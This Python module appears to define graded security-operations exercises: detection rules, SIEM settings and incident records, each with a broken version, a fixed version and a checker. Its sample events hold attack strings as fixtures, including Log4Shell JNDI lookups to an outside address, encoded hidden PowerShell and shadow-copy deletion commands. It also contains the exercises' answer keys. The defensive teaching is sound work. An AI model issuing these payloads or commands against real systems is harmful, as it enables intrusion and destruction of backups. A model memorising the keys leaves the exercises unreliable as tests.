"""Detection engineering and incident handling faults (technology `soc`).

Detection rules are evaluated against the sample events printed at the top of the rule file: `selection` / `filter` match fields
(`field`, `field|contains`, `field|startswith`, `field|endswith`, `field|gte`; a list means any of), `any_of` is a list of blocks of
which at least one must also match, and with `group_by` plus
`threshold` a group alerts when it has that many selected events.
"""

from __future__ import annotations

from .practice_dso_kit import Mod, as_list, req, truthy


def _one(actual, op: str, want) -> bool:
    if actual is None:
        return False
    if op == "gte":
        return float(actual) >= float(want)
    a, w = str(actual).lower(), str(want).lower()
    return {"": a == w, "contains": w in a, "startswith": a.startswith(w), "endswith": a.endswith(w)}[op]


def _match(event: dict, block: dict) -> bool:
    for key, want in block.items():
        name, _, op = str(key).partition("|")
        if not any(_one(event.get(name), op, w) for w in as_list(want)):
            return False
    return True


def alerts(rule: dict, events: list[dict]) -> set:
    picked = [e for e in events if _match(e, rule["selection"]) and not (rule.get("filter") and _match(e, rule["filter"]))
              and (not rule.get("any_of") or any(_match(e, b) for b in rule["any_of"]))]
    by = rule.get("group_by")
    if not by:
        return {e["id"] for e in picked}
    seen: dict = {}
    for e in picked:
        mark = e.get(rule["distinct"]) if rule.get("distinct") else e["id"]
        seen.setdefault(e.get(by), set()).add(mark)
    return {k for k, v in seen.items() if len(v) >= int(rule["threshold"])}


def _ev(*rows) -> list[dict]:
    return [{"id": f"e{i}", **r} for i, r in enumerate(rows, 1)]


def _head(events: list[dict]) -> str:
    return "# Sample events seen last week:\n" + "".join("#   " + " ".join(f"{k}={v}" for k, v in e.items()) + "\n" for e in events)


def rule(key, name, events, expected, bad, good, **kw) -> Mod:
    def need(d):
        got = alerts(d, events)
        missed, noise = sorted(map(str, set(expected) - got)), sorted(map(str, got - set(expected)))
        return req((not missed, f"the attack is not detected (missed: {', '.join(missed)})"), (not noise, f"the rule raises false positives ({', '.join(noise)})"))

    return Mod(key, name, f"detections/{key}.yml", _head(events) + bad, _head(events) + good,
               lambda d: req((isinstance(d, dict) and d.get("selection") and d.get("title"), "the rule lost its title or selection")), need, **kw)


def _fails(src, n, **kw):
    return [{"event": "login_failed", "src_ip": src, **kw} for _ in range(n)]


BRUTE = _ev(*_fails("203.0.113.9", 12, user="root"), *_fails("10.0.0.7", 3, user="asha"), {"event": "login_ok", "src_ip": "10.0.0.7", "user": "asha"})
SPRAY = _ev(*[{"event": "login_failed", "src_ip": "198.51.100.4", "user": u} for u in ("asha", "ben", "chen", "dia", "eli", "fay")],
            *_fails("10.0.0.8", 7, user="ben"))
PSH = _ev({"process": "powershell.exe", "cmdline": "powershell -nop -w hidden -enc SQBFAFgA", "parent": "winword.exe"},
          {"process": "powershell.exe", "cmdline": "powershell -EncodedCommand aQBlAHgA", "parent": "explorer.exe"},
          {"process": "powershell.exe", "cmdline": "powershell -File C:\\ops\\backup.ps1", "parent": "svchost.exe"},
          {"process": "cmd.exe", "cmdline": "cmd /c dir", "parent": "explorer.exe"})
BEACON = _ev(*[{"event": "proxy", "host": "ws14", "domain": "cdn-sync.badhost.top", "bytes": 312} for _ in range(20)],
             *[{"event": "proxy", "host": "ws02", "domain": "updates.vendor.com", "bytes": 310} for _ in range(20)],
             {"event": "proxy", "host": "ws03", "domain": "news.example.org", "bytes": 9000})
DNSX = _ev({"event": "dns", "host": "db1", "query_len": 180, "domain": "x.t1.evil.net", "qtype": "TXT"},
           {"event": "dns", "host": "db1", "query_len": 201, "domain": "y.t1.evil.net", "qtype": "TXT"},
           {"event": "dns", "host": "mail", "query_len": 44, "domain": "example.com", "qtype": "TXT"},
           {"event": "dns", "host": "ws02", "query_len": 130, "domain": "a1.akamai.net", "qtype": "A"})
L4J = _ev({"event": "http", "uri": "/login", "ua": "${jndi:ldap://203.0.113.7/a}"}, {"event": "http", "uri": "/?q=${JNDI:rmi://x/y}", "ua": "curl"},
          {"event": "http", "uri": "/docs/jndi-tutorial", "ua": "Mozilla"}, {"event": "http", "uri": "/", "ua": "Mozilla"})
ADMIN = _ev({"event_id": 4732, "group": "Administrators", "actor": "tmp_svc", "member": "backdoor"}, {"event_id": 4728, "group": "Domain Admins", "actor": "jdoe", "member": "svc9"},
            {"event_id": 4732, "group": "Administrators", "actor": "idm-sync", "member": "new-hire"}, {"event_id": 4732, "group": "Print Operators", "actor": "helpdesk", "member": "kim"},
            {"event_id": 4624, "group": "-", "actor": "jdoe", "member": "-"})
CLEAR = _ev({"event_id": 1102, "host": "dc1", "actor": "mallory"}, {"event_id": 104, "host": "web1", "actor": "mallory"}, {"event_id": 4624, "host": "dc1", "actor": "asha"},
            {"event_id": 6005, "host": "web1", "actor": "system"})
RANSOM = _ev({"process": "vssadmin.exe", "cmdline": "vssadmin delete shadows /all /quiet"}, {"process": "wmic.exe", "cmdline": "wmic shadowcopy delete"},
             {"process": "vssadmin.exe", "cmdline": "vssadmin list shadows"}, {"process": "bcdedit.exe", "cmdline": "bcdedit /enum"})
TRAVEL = _ev({"event": "login_ok", "user": "asha", "country": "IN"}, {"event": "login_ok", "user": "asha", "country": "BR"},
             {"event": "login_ok", "user": "ben", "country": "US"}, {"event": "login_ok", "user": "ben", "country": "US"}, {"event": "login_failed", "user": "ben", "country": "RU"})


def _triage(key, name, path, header, bad, good, need, **kw) -> Mod:
    keys = [ln.split(":")[0] for ln in good.splitlines() if ln and ln[0] not in " -#"]
    return Mod(key, name, path, header + bad, header + good,
               lambda d: req((isinstance(d, dict) and set(keys) <= set(d), "sections of the record were removed")), need, **kw)


MODS = [
    rule("bruteforce", "a brute-force rule that never fires", BRUTE, {"203.0.113.9"},
         "title: Brute force from one address\nselection:\n  event: logon_failure\ngroup_by: src_ip\nthreshold: 100\n",
         "title: Brute force from one address\nselection:\n  event: login_failed\ngroup_by: src_ip\nthreshold: 10\n",
         task="The brute-force rule alerts on the attacking address and not on a user who mistyped", sym="Twelve password guesses against root produced no alert.",
         look="the event name and threshold", concept="A rule must use the field values the source actually emits.", change="select event login_failed and set threshold 10 per src_ip",
         kw=("siem", "brute", "troubleshoot", "threat")),
    rule("spray", "password spraying that stays under the radar", SPRAY, {"198.51.100.4"},
         "title: Password spray\nselection:\n  event: login_failed\ngroup_by: user\nthreshold: 5\n",
         "title: Password spray\nselection:\n  event: login_failed\ngroup_by: src_ip\ndistinct: user\nthreshold: 5\n",
         task="The spray rule counts different accounts per source address", sym="One address tried six accounts once each and nothing alerted, while a forgetful user did.",
         look="what the rule groups and counts", concept="Spraying is one source against many accounts.", change="group by src_ip, count distinct user with threshold 5",
         kw=("iam", "security", "vulnerability", "hunting")),
    rule("powershell", "encoded PowerShell that is not flagged", PSH, {"e1", "e2"},
         "title: Encoded PowerShell\nselection:\n  process: powershell.exe\n",
         "title: Encoded PowerShell\nselection:\n  process: powershell.exe\n  cmdline|contains:\n    - ' -enc '\n    - ' -encodedcommand '\n",
         task="The rule flags encoded PowerShell only", sym="Every scheduled script raises an alert, so the encoded one from Word was ignored.",
         look="the conditions on the command line", concept="Detect the behaviour, not the program.", change="add cmdline|contains for ' -enc ' and ' -encodedcommand '",
         kw=("edr", "endpoint", "forensics")),
    rule("beacon", "command-and-control beaconing that goes unseen", BEACON, {"ws14"},
         "title: Beaconing\nselection:\n  event: proxy\n  bytes|gte: 5000\ngroup_by: host\nthreshold: 10\n",
         "title: Beaconing\nselection:\n  event: proxy\nfilter:\n  domain|endswith: .vendor.com\ngroup_by: host\nthreshold: 10\n",
         task="The beacon rule finds repeated small requests and exempts the known updater", sym="A workstation has been calling an unknown domain every minute for days.",
         look="size condition, filter and grouping", concept="Beacons are small and regular; allow-list known updaters narrowly.", change="drop the bytes condition and filter domain|endswith .vendor.com",
         kw=("threat", "hunting", "c2", "firewall", "automation")),
    rule("dnsexfil", "DNS tunnelling that is missed", DNSX, {"e1", "e2"},
         "title: DNS exfiltration\nselection:\n  event: dns\n  qtype: TXT\n",
         "title: DNS exfiltration\nselection:\n  event: dns\n  qtype: TXT\n  query_len|gte: 100\n",
         task="The DNS rule flags long TXT queries only", sym="Database data left through DNS while the rule drowned in mail lookups.",
         look="the query length condition", concept="Tunnels encode data in long labels.", change="keep qtype TXT and add query_len|gte 100", kw=("ids", "ips", "exfil", "backup")),
    rule("log4shell", "a Log4Shell rule that attackers slip past", L4J, {"e1", "e2"},
         "title: JNDI lookup\nselection:\n  event: http\n  ua|contains: jndi\n",
         "title: JNDI lookup\nselection:\n  event: http\nany_of:\n  - ua|contains: '${jndi:'\n  - uri|contains: '${jndi:'\n",
         task="The rule catches the lookup string in the user agent and the URI", sym="An exploit in the query string was not detected.",
         look="which fields are searched", concept="Attackers choose the field; search every one that reaches the logger.", change="use any_of with ua|contains and uri|contains of the ${jndi: string",
         kw=("vulnerability", "ids", "cve")),
    rule("admingroup", "privileged group changes that go unnoticed", ADMIN, {"e1", "e2"},
         "title: Privileged group change\nselection:\n  event_id: 4732\n  group: Administrators\n",
         "title: Privileged group change\nselection:\n  event_id: [4728, 4732]\n  group: [Administrators, Domain Admins]\nfilter:\n  actor: idm-sync\n",
         task="Additions to local and domain administrator groups alert, except by the identity sync account", sym="A new domain administrator appeared with no alert.",
         look="event ids, groups and the exception", concept="4732 is a local group change, 4728 a global one.", change="match ids 4728 and 4732 for Administrators and Domain Admins and filter actor idm-sync",
         kw=("iam", "compliance", "integration", "security")),
    rule("logclear", "cleared event logs that raise nothing", CLEAR, {"e1", "e2"},
         "title: Event log cleared\nselection:\n  event_id: 1102\n  host: web1\n",
         "title: Event log cleared\nselection:\n  event_id: [1102, 104]\n",
         task="Clearing any event log on any host alerts", sym="An intruder cleared the logs on the domain controller unnoticed.",
         look="event ids and the host restriction", concept="1102 is the security log, 104 the other logs.", change="select event_id 1102 and 104 on every host",
         kw=("forensics", "production", "compliance")),
    rule("shadow", "ransomware preparation that is not caught", RANSOM, {"e1", "e2"},
         "title: Shadow copy deletion\nselection:\n  process: vssadmin.exe\n",
         "title: Shadow copy deletion\nselection:\n  cmdline|contains:\n    - delete shadows\n    - shadowcopy delete\n",
         task="Both ways of deleting shadow copies alert and listing them does not", sym="Backups vanished before the encryption started and only a harmless list command had alerted.",
         look="whether the program or the action is matched", concept="Match the destructive action.", change="match cmdline|contains 'delete shadows' or 'shadowcopy delete'",
         kw=("backup", "incident", "response")),
    rule("travel", "impossible travel that is not detected", TRAVEL, {"asha"},
         "title: Impossible travel\nselection:\n  event: login_ok\ngroup_by: user\nthreshold: 2\n",
         "title: Impossible travel\nselection:\n  event: login_ok\ngroup_by: user\ndistinct: country\nthreshold: 2\n",
         task="Successful logins from two countries alert; repeat logins from one do not", sym="Every user who logs in twice is reported as travelling.",
         look="what is counted per user", concept="Count distinct countries, not logins.", change="add distinct: country to the grouping", kw=("iam", "identity", "observability")),
    _triage("phishing", "a phishing incident recorded wrongly", "cases/phishing.yml",
            "# Evidence: mail from billing@paypa1-secure.com, link http://198.51.100.23/verify, attachment invoice.xlsm\n"
            "# (sha256 9b1c44f0e2), opened by 3 users; one host (FIN-07) ran the macro.\n",
            "severity: low\nsender_domain: paypal.com\nurl_ip: ''\nhash: ''\naffected_hosts: []\nstatus: closed\n",
            "severity: high\nsender_domain: paypa1-secure.com\nurl_ip: 198.51.100.23\nhash: 9b1c44f0e2\naffected_hosts: [FIN-07]\nstatus: containment\n",
            lambda d: req((d["severity"] in ("high", "critical"), "a macro executed on a finance host; severity is too low"), (d["sender_domain"] == "paypa1-secure.com", "record the real sender domain"),
                          (d["url_ip"] == "198.51.100.23" and str(d["hash"]) == "9b1c44f0e2", "the indicators are missing"), (d["affected_hosts"] == ["FIN-07"], "list the host that ran the macro"),
                          (d["status"] == "containment", "the case cannot be closed before containment")),
            task="The phishing case carries the right severity, indicators, affected host and status", sym="A phishing ticket was closed as low with no indicators.",
            look="the fields against the evidence header", concept="Indicators copied exactly are what blocking and hunting use.", change="severity high, the look-alike domain, IP and hash, host FIN-07, status containment",
            kw=("incident", "operate", "response", "forensics")),
    _triage("blocklist", "a block list that cuts off the wrong addresses", "response/firewall-block.yml",
            "# Attackers seen: 203.0.113.44 and 198.51.100.77.  Our office NAT is 192.0.2.10, the monitoring probe 10.0.9.5.\n",
            "block:\n  - 0.0.0.0/0\n  - 192.0.2.10\nexpires_hours: 0\ndirection: inbound\n",
            "block:\n  - 203.0.113.44/32\n  - 198.51.100.77/32\nexpires_hours: 72\ndirection: both\n",
            lambda d: req((sorted(str(x).split("/")[0] for x in d["block"]) == ["198.51.100.77", "203.0.113.44"], "block exactly the two attacker addresses"),
                          (all(str(x).endswith("/32") or "/" not in str(x) for x in d["block"]), "block single hosts, not whole ranges"),
                          (0 < int(d["expires_hours"]) <= 168, "give the block an expiry of at most a week"), (d["direction"] == "both", "outbound connections to the attacker must be stopped too")),
            task="Only the attackers are blocked, in both directions, for a limited time", sym="The emergency block rule took the whole office offline.",
            look="addresses, expiry and direction", concept="Containment must not become an outage.", change="block the two /32 addresses, expiry 72 hours, direction both",
            kw=("firewall", "automation", "containment")),
    _triage("ingest", "a log source parsed into the wrong fields", "siem/parser.yml",
            "# Raw line: 2026-03-04T10:11:12Z fw1 action=deny src=203.0.113.5 dst=10.0.0.4 dport=3389\n",
            "source: firewall\nfields:\n  timestamp: host\n  src_ip: dst\n  dest_ip: src\n  dest_port: port\ntimezone: local\n",
            "source: firewall\nfields:\n  timestamp: time\n  src_ip: src\n  dest_ip: dst\n  dest_port: dport\ntimezone: UTC\n",
            lambda d: req((d["fields"].get("timestamp") == "time", "the timestamp is taken from the wrong part of the line"), (d["fields"].get("src_ip") == "src" and d["fields"].get("dest_ip") == "dst", "source and destination are swapped"),
                          (d["fields"].get("dest_port") == "dport", "the destination port is empty in every search"), (d["timezone"] == "UTC", "the trailing Z means the time is UTC")),
            task="Firewall events are parsed into the correct fields in UTC", sym="Searches show our own server as the attacker and events hours out of order.",
            look="the field mapping and time zone", concept="Wrong normalisation silently breaks every rule.", change="map time, src, dst and dport correctly and set UTC",
            kw=("siem", "integration", "ids", "observability")),
    _triage("retention", "evidence deleted before anyone can use it", "siem/retention.yml",
            "# Policy: auth and firewall logs searchable 90 days, kept 365 days; archives must be immutable.\n",
            "hot_days: 1\ntotal_days: 7\nimmutable_archive: false\nindexes: [auth, firewall]\n",
            "hot_days: 90\ntotal_days: 365\nimmutable_archive: true\nindexes: [auth, firewall]\n",
            lambda d: req((set(d["indexes"]) >= {"auth", "firewall"}, "an index was dropped"), (int(d["hot_days"]) >= 90, "logs must be searchable for 90 days"),
                          (int(d["total_days"]) >= 365, "logs must be kept for a year"), (truthy(d["immutable_archive"]), "an attacker can rewrite the archive")),
            task="Logs are searchable for 90 days and kept immutably for a year", sym="The investigation needs last month's logins and they are gone.",
            look="retention periods and archive setting", concept="Attackers are often found weeks later.", change="hot 90, total 365 and an immutable archive",
            kw=("compliance", "backup", "forensics", "siem")),
    _triage("edr", "endpoint protection that only watches", "edr/policy.yml",
            "# Servers must never be auto-isolated; workstations must be.\n",
            "mode: detect\nisolate:\n  workstations: false\n  servers: true\ntamper_protection: false\nexclusions:\n  - 'C:\\'\n",
            "mode: prevent\nisolate:\n  workstations: true\n  servers: false\ntamper_protection: true\nexclusions:\n  - 'C:\\Program Files\\BackupAgent\\'\n",
            lambda d: req((d["mode"] == "prevent", "the agent only detects"), (d["isolate"]["workstations"] is True and d["isolate"]["servers"] is False, "isolate workstations automatically and never servers"),
                          (truthy(d["tamper_protection"]), "malware can switch the agent off"), (d["exclusions"] == ["C:\\Program Files\\BackupAgent\\"], "the whole drive is excluded from scanning")),
            task="The EDR policy blocks, isolates workstations only and cannot be disabled or bypassed", sym="Malware ran from C: while the agent logged it and did nothing.",
            look="mode, isolation, tamper protection and exclusions", concept="A broad exclusion switches protection off.", change="prevent mode, isolate workstations not servers, tamper protection on, exclude only the backup agent folder",
            kw=("edr", "endpoint", "automation")),
    _triage("keyleak", "a leaked cloud key that is still usable", "response/key-compromise.yml",
            "# Key AKIA-CI-7 of user ci-bot was pushed to a public repository; it created user 'support-x'.\n",
            "steps:\n  - delete_repository\nrevoked_key: ''\nremoved_users: []\nreview_logs: false\n",
            "steps:\n  - deactivate_key\n  - rotate_key\n  - remove_persistence\n  - review_logs\nrevoked_key: AKIA-CI-7\nremoved_users: [support-x]\nreview_logs: true\n",
            lambda d: req((d["steps"][:1] == ["deactivate_key"], "deactivate the key first; deleting the repository does not revoke it"), ({"rotate_key", "remove_persistence", "review_logs"} <= set(d["steps"]), "rotation, persistence removal or log review is missing"),
                          (d["revoked_key"] == "AKIA-CI-7", "name the leaked key"), (d["removed_users"] == ["support-x"], "the attacker's user still exists"), (truthy(d["review_logs"]), "the key's activity was not reviewed")),
            task="The response revokes the key first, removes the attacker's user and reviews activity", sym="The repository was deleted but the leaked key still works.",
            look="the order of the steps and what is recorded", concept="Revoke, then eradicate, then verify.", change="deactivate, rotate, remove support-x and review logs, recording AKIA-CI-7",
            kw=("iam", "cloud", "incident", "security")),
    _triage("vulnprio", "patching in the wrong order", "vuln/priorities.yml",
            "# Findings: V1 CVSS 9.8 internet-facing, exploited in the wild.  V2 CVSS 9.1 lab host, no exploit.\n"
            "#           V3 CVSS 7.5 internet-facing, public exploit.    V4 CVSS 5.3 internal.\n",
            "order: [V2, V1, V4, V3]\ndue_days:\n  V1: 90\n  V3: 90\n",
            "order: [V1, V3, V2, V4]\ndue_days:\n  V1: 2\n  V3: 14\n",
            lambda d: req((d["order"] == ["V1", "V3", "V2", "V4"], "rank by exploitation and exposure, not score alone"), (0 < d["due_days"]["V1"] <= 3, "an actively exploited internet-facing flaw cannot wait"),
                          (0 < d["due_days"]["V3"] <= 14, "a public exploit on an exposed host needs a fix within two weeks")),
            task="Findings are ordered by real risk with matching deadlines", sym="The team patched a lab machine while an exploited web flaw stayed open.",
            look="order and due dates", concept="Exposure and exploitation outrank the base score.", change="order V1, V3, V2, V4 with V1 due in 2 days and V3 in 14",
            kw=("vulnerability", "production")),
    _triage("forensics", "evidence collected in an order that destroys it", "forensics/collection.yml",
            "# Suspected live intrusion on web1.  Collect the most volatile evidence first and prove integrity.\n",
            "steps: [power_off, copy_disk, memory_dump, network_connections]\nhash_evidence: false\nwork_on: original\n",
            "steps: [memory_dump, network_connections, copy_disk, power_off]\nhash_evidence: true\nwork_on: copy\n",
            lambda d: req((d["steps"].index("memory_dump") < d["steps"].index("copy_disk") and d["steps"].index("network_connections") < d["steps"].index("copy_disk"), "capture volatile data before the disk"),
                          (d["steps"][-1] == "power_off", "powering off loses memory; do it last"), (truthy(d["hash_evidence"]), "evidence without hashes cannot be verified"), (d["work_on"] == "copy", "analyse a copy, not the original")),
            task="Volatile evidence is captured first, hashed and analysed on a copy", sym="The last investigation lost the memory of the host and altered the disk.",
            look="the step order and handling flags", concept="Order of volatility.", change="memory, connections, disk, then power off; hash everything and work on a copy",
            kw=("forensics", "incident", "troubleshoot")),
    _triage("suppression", "a suppression that hides real attacks", "siem/suppressions.yml",
            "# The vulnerability scanner 10.0.9.50 triggers port-scan alerts every night between 01:00 and 03:00.\n",
            "suppress:\n  rule: '*'\n  source: 10.0.0.0/8\n  window: always\n  expires: never\n",
            "suppress:\n  rule: port-scan\n  source: 10.0.9.50/32\n  window: '01:00-03:00'\n  expires: '2027-06-30'\n",
            lambda d: req((d["suppress"]["rule"] == "port-scan", "only the port-scan rule is noisy"), (str(d["suppress"]["source"]) in ("10.0.9.50", "10.0.9.50/32"), "only the scanner may be suppressed"),
                          (str(d["suppress"]["window"]) == "01:00-03:00", "limit it to the scan window"), (str(d["suppress"]["expires"]) != "never", "suppressions need a review date")),
            task="Only the scanner's nightly port-scan alerts are suppressed, with a review date", sym="No internal alert of any kind has fired for a month.",
            look="rule, source, window and expiry", concept="Tune narrowly and temporarily.", change="rule port-scan, source 10.0.9.50/32, window 01:00-03:00 and an expiry date",
            kw=("ids", "siem", "troubleshoot", "observability")),
]

# academy series -> the modules that teach the topic in its name
TOPICS = {
    'siem': ('ingest', 'retention', 'suppression', 'bruteforce'),
    'edr': ('edr', 'powershell'),
    'incident-response': ('phishing', 'keyleak'),
    'threat-hunting': ('beacon', 'dnsexfil', 'spray'),
    'forensics': ('forensics', 'logclear'),
    'vulnerability': ('vulnprio', 'log4shell'),
    'firewall': ('blocklist', 'ingest'),
    'ids-ips': ('log4shell', 'dnsexfil', 'suppression'),
    'iam-security': ('admingroup', 'travel', 'spray', 'keyleak'),
    'compliance': ('retention', 'logclear'),
}
